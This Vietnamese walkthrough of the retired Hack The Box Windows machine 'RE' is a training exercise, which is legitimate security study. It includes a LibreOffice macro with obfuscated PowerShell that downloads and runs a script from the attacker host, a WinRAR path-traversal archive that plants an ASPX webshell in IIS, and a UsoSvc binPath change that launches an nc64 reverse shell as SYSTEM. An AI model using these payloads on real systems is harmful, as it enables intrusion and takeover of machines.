# RE

- **Loại:** Machine
- **OS:** Windows
- **Độ khó:** Hard
- **Trạng thái:** Retired

## Tóm tắt (Attack Path)

`Nmap + ffuf + smbclient` → `Upload file .ods chứa macro obfuscated (RCE user luke)` → `Phân tích process_samples.ps1 & khai thác WinRAR path traversal (Evil-WinRAR-Gen) ghi webshell vào IIS DocumentRoot` → `Privilege Escalation (UsoSvc AllAccess → SYSTEM)` → `Đọc EFS key / user.txt & root.txt`

---

# 1. Reconnaissance
## 1.1 Nmap

Quét toàn bộ cổng TCP và dịch vụ trên máy mục tiêu:
```
nmap -p- -sV -sC -v 10.129.27.123
```

![step-01](images/step-01.png)
## 1.2 ffuf

```
ffuf -u http://10.129.27.123/FUZZ -w /usr/share/wordlists/dirb/common.txt -fc 404 -s
```

![step-02](images/step-02.png)

## 1.3 Metasploit

```
msfconsole
use auxiliary/scanner/smb/smb_version
```
![step-03](images/step-03.png)


## 1.4 smbclient
```
smbclient --no-pass -L //10.129.27.123 -N
```
![step-04](images/step-04.png)

# 2. Initial Access
## 2.1 RCE user luke

### 2.1.1 Reverse Shell qua Macro `.ods`
- Dựa vào bài viết mình phân tích được web xử lí file macro .ods và thông thường các file shell thường sẽ bị bộ lọc cơ bản
=> Từ đấy mình sẽ 1 shell trong file `shell.ods` + rối mã bằng invoke-obfuscation + tạo `event` tự kích hoạt file .ods
```
Sub Main

    Shell("cmd  /cpowErSHElL  "".('{0}{1}' -f 'ie','x')(&('{0}{1}{2}' -f 'new-o','b','ject') ('net.webc'+'l'+'i'+'ent')).('download'+'s'+'trin'+'g').Invoke(('ht'+'tp:/'+'/10'+'.'+'10.15.'+'80/shel'+'l.ps1'))""")

End Sub
```

![step-05](images/step-05.png)

output: Thu được revershell

![step-06](images/step-06.png)

truy cập vào thư mục `C:\Users\luke\Documents`

``` process_samples.ps1
PS C:\Users\luke\Documents> type process_samples.ps1
$process_dir = "C:\Users\luke\Documents\malware_process"
$files_to_analyze = "C:\Users\luke\Documents\ods"
$yara = "C:\Users\luke\Documents\yara64.exe"
$rule = "C:\Users\luke\Documents\ods.yara"

while($true) {
        # Get new samples
        move C:\Users\luke\Documents\malware_dropbox\* $process_dir

        # copy each ods to zip file
        Get-ChildItem $process_dir -Filter *.ods | 
        Copy-Item -Destination {$_.fullname -replace ".ods", ".zip"}

        Get-ChildItem $process_dir -Filter *.zip | ForEach-Object {

                # unzip archive to get access to content
                $unzipdir = Join-Path $_.directory $_.Basename
                New-Item -Force -ItemType directory -Path $unzipdir | Out-Null
                Expand-Archive $_.fullname -Force -ErrorAction SilentlyContinue -DestinationPath $unzipdir

                # yara to look for known malware
                $yara_out = & $yara -r $rule $unzipdir
                $ods_name = $_.fullname -replace ".zip", ".ods"
                if ($yara_out.length -gt 0) {
                        Remove-Item $ods_name
                }
        }


        # if any ods files left, make sure they launch, and then archive:
        $files = ls $process_dir\*.ods
        if ( $files.length -gt 0) { 
                # launch ods files
                Invoke-Item "C:\Users\luke\Documents\malware_process\*.ods"
                Start-Sleep -s 5

                # kill open office, sleep
                Stop-Process -Name soffice*
                Start-Sleep -s 5

                #& 'C:\Program Files (x86)\WinRAR\Rar.exe' a -ep $process_dir\temp.rar $process_dir\*.ods 2>&1 | Out-Null
                Compress-Archive -Path "$process_dir\*.ods" -DestinationPath "$process_dir\temp.zip"
                $hash = (Get-FileHash -Algorithm MD5 $process_dir\temp.zip).hash
                # Upstream processing may expect rars. Rename to .rar
                Move-Item -Force -Path $process_dir\temp.zip -Destination $files_to_analyze\$hash.rar
        }

        Remove-Item -Recurse -force -Path $process_dir\*
        Start-Sleep -s 5
}

```

*giải thích* : 
- Đoạn code này sẽ giải nén 1 file nằm trong `$files_to_analyze = "C:\Users\luke\Documents\ods`
- Và mình sẽ phải drop 1 file .r bị lỗi -> C:\users\luke\Documents\ods\
- Rồi đợi ai đó giải nén file rar bừng rar
- Và bài lab này liên quan đến CVE này. [link](https://github.com/manulqwerty/Evil-WinRAR-Gen/blob/master/requirements.txt)
Để thử nghiệm với dự đoán trên thì mình sẽ up 1 file txt lên trước thử xem
``` kali
python3 winrar_exploit.py -o test.rar -e hacked.txt -p 'c:\windows\temp\'
```

![step-07](images/step-07.png)

output:
![step-08](images/step-08.png)

Và chúng ta thấy người giải nén chính là RE\cam
![step-09](images/step-09.png)

### 2.1.2 Ghi webshell vào IIS DocumentRoot
```
icacls c:\inetpub\wwwroot\
```
ouput:
![step-10](images/step-10.png)

Tạo ra payload winrar chưa shell.aspx
```
python3 winrar_exploit.py -o shell.rar -e shell.aspx -p 'c:\inetpub\wwwroot\re\'
```
outut
![step-11](images/step-11.png)

Bên victim:
```
PS C:\users\luke\Documents\ods> iwr 10.10.15.80/shell.rar -outfile shell.rar
```
output:
 ![step-12](images/step-12.png)
# 3. Privilege Escalation

## 3.1 Quét hệ thống với WinPEAS & Khai thác Service `UsoSvc`
Sau khi có webshell rồi -> quét Winpeas
```
Arguments: /c C:\Windows\Temp\win.exe >  C:\Windows\Temp\win.txt
```

![step-13](images/step-13.png)

Thu được thông tin sau
![step-14](images/step-14.png)
![step-15](images/step-15.png)

service UsoSvc được chạy dưới quyền `NT AUTHORITY\SYSTEM` mà user `iis apppool\re`
được cấp `AllAccess` và `strart` từ đấy có thể thể => privi esc

Thay đổi `BINARY_PATH_NAME` -> Khởi động lại service UsoSvc  -> Thực thi tệp thi hành mới
```
PS C:\Windows\Temp> sc.exe config UsoSvc binPath= "C:\Windows\Temp\nc64.exe 10.10.15.80 6666 -e cmd.exe"
[SC] ChangeServiceConfig SUCCESS
PS C:\Windows\Temp> sc stop usosvc
PS C:\Windows\Temp>sc start usosvc
```

![step-16](images/step-16.png)
![step-17](images/step-17.png)

output:
![step-18](images/step-18.png)

**thiếu decryption key**

cipher /c C:\Users\luke\Desktop\user.txt

```
cipher /c C:\Users\luke\Desktop\user.txt
```
![step-19](images/step-19.png)

File `user.txt` đang hiện icon ổ khóa màu vàng trong Explorer — đây là dấu hiệu file đang được **mã hóa bằng EFS (Encrypting File System)** của Windows, không phải do quyền NTFS thông thường.

xfreerdp3: giả lập máy thật

xong đổi pass word cuby rồi cat 2 flag

